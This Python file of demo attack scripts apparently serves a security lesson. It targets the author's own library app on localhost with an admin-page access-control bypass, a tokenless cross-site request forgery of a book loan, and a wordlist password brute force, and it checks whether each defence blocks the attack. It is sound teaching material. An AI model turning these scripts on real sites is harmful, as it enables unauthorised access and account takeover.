"""Attack scripts for the live demo. Attacks ONLY our own app on localhost.

Start the app first (see README), then run one of:
    python demo_attacks.py rbac
    python demo_attacks.py csrf
    python demo_attacks.py bruteforce
Run each once with the defence OFF and once with it ON.
"""
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:5000"


class Browser:
    """A tiny browser: keeps cookies, never follows redirects, returns (status, body)."""

    class _NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *args, **kwargs):
            return None

    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar), self._NoRedirect)

    def request(self, path, data=None):
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        try:
            with self.opener.open(BASE + path, body, timeout=10) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def token(self, path):
        _, html = self.request(path)
        found = re.search(r'name="csrf_token" value="([0-9a-f]+)"', html)
        return found.group(1) if found else ""

    def login(self, username, password):
        # a script can read the login form's token like a browser does
        return self.request("/login", {"username": username, "password": password,
                                       "csrf_token": self.token("/login")})


def verdict(blocked):
    return "BLOCKED   (defence is ON)" if blocked else "SUCCEEDED (defence is OFF)"


def attack_rbac():
    print("Attack: student 'alice' opens /admin/records by typing the URL")
    alice = Browser()
    alice.login("alice", "Alice#Pass1")
    status, body = alice.request("/admin/records")
    print("  HTTP status:", status)
    print("  Sees every user's loans:", "All loan records" in body)
    print("  Result:", verdict(status == 403))


def attack_csrf():
    print("Attack: a page on another site makes alice's browser POST /borrow/3 (no token)")
    alice = Browser()
    alice.login("alice", "Alice#Pass1")
    status, _ = alice.request("/borrow/3", {})          # cookie is sent, token is missing
    _, loans = alice.request("/my-loans")
    created = "A Short History of Cables" in loans
    print("  HTTP status:", status)
    print("  Loan was created behind alice's back:", created)
    print("  Result:", verdict(not created))
    if created:                                         # tidy up so the demo can be repeated
        loan_id = re.search(r"/return/(\d+)", loans).group(1)
        alice.request("/return/" + loan_id, {"csrf_token": alice.token("/my-loans")})


def attack_bruteforce():
    print("Attack: guess alice's password from a wordlist")
    wordlist = ["123456", "password", "qwerty", "letmein", "library", "Alice#Pass1", "iloveyou"]
    attacker = Browser()
    for tries, guess in enumerate(wordlist, start=1):
        status, _ = attacker.login("alice", guess)
        print("  try %d: %-12s -> HTTP %d" % (tries, guess, status))
        if status == 302:
            print("  Password found after %d tries." % tries)
            print("  Result:", verdict(False))
            return
        if status == 429:
            print("  Locked out on try %d: even the right password is refused." % tries)
            print("  Result:", verdict(True))
            return
    print("  Not found.")


ATTACKS = {"rbac": attack_rbac, "csrf": attack_csrf, "bruteforce": attack_bruteforce}

if __name__ == "__main__":
    if len(sys.argv) != 2 or sys.argv[1] not in ATTACKS:
        sys.exit(__doc__)
    ATTACKS[sys.argv[1]]()
